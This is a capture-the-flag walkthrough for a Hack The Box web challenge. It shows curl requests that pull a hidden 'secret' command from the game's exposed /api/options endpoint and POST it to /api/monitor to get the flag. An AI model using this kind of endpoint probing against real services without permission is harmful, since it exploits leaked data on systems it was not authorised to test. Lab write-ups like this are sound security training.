# [Flag Command](https://app.hackthebox.com/challenges/Flag%2520Command)

Embark on the "Dimensional Escape Quest" where you wake up in a mysterious forest maze that's not quite of this world. Navigate singing squirrels, mischievous nymphs, and grumpy wizards in a whimsical labyrinth that may lead to otherworldly surprises. Will you conquer the enchanted maze or find yourself lost in a different dimension of magical challenges? The journey unfolds in this mystical escape!

---

## 1. Pull the command list from the API

Request the endpoint that the game's JavaScript uses to load its commands:

```bash
curl -s 'http://TARGET_IP:35470/api/options'
```

Output:

```json
{
  "allPossibleCommands": {
    "1": ["HEAD NORTH", "HEAD WEST", "HEAD EAST", "HEAD SOUTH"],
    "2": [
      "GO DEEPER INTO THE FOREST",
      "FOLLOW A MYSTERIOUS PATH",
      "CLIMB A TREE",
      "TURN BACK"
    ],
    "3": [
      "EXPLORE A CAVE",
      "CROSS A RICKETY BRIDGE",
      "FOLLOW A GLOWING BUTTERFLY",
      "SET UP CAMP"
    ],
    "4": [
      "ENTER A MAGICAL PORTAL",
      "SWIM ACROSS A MYSTERIOUS LAKE",
      "FOLLOW A SINGING SQUIRREL",
      "BUILD A RAFT AND SAIL DOWNSTREAM"
    ],
    "secret": ["Blip-blop, in a pickle with a hiccup! Shmiggity-shmack"]
  }
}
```

Keys `1` to `4` are the choices shown at each step of the maze. The `secret` key is never shown in the game, but the server still sends it to every client. Its value, `Blip-blop, in a pickle with a hiccup! Shmiggity-shmack`, is the hidden command.

You can see the same response in the browser by opening DevTools, going to the Network tab, reloading the page, and selecting the `options` request.

## 2. Send the secret command to the monitor endpoint

POST the secret string as the `command` field of a JSON body:

```bash
curl -s -X POST 'http://TARGET_IP:35470/api/monitor' \
  -H 'Content-Type: application/json' \
  --data-raw '{"command":"Blip-blop, in a pickle with a hiccup! Shmiggity-shmack"}'
```

<img width="684" height="129" alt="SCREEN01" src="https://github.com/user-attachments/assets/c84909ab-9cc9-4da0-af75-f48592b095c4" />
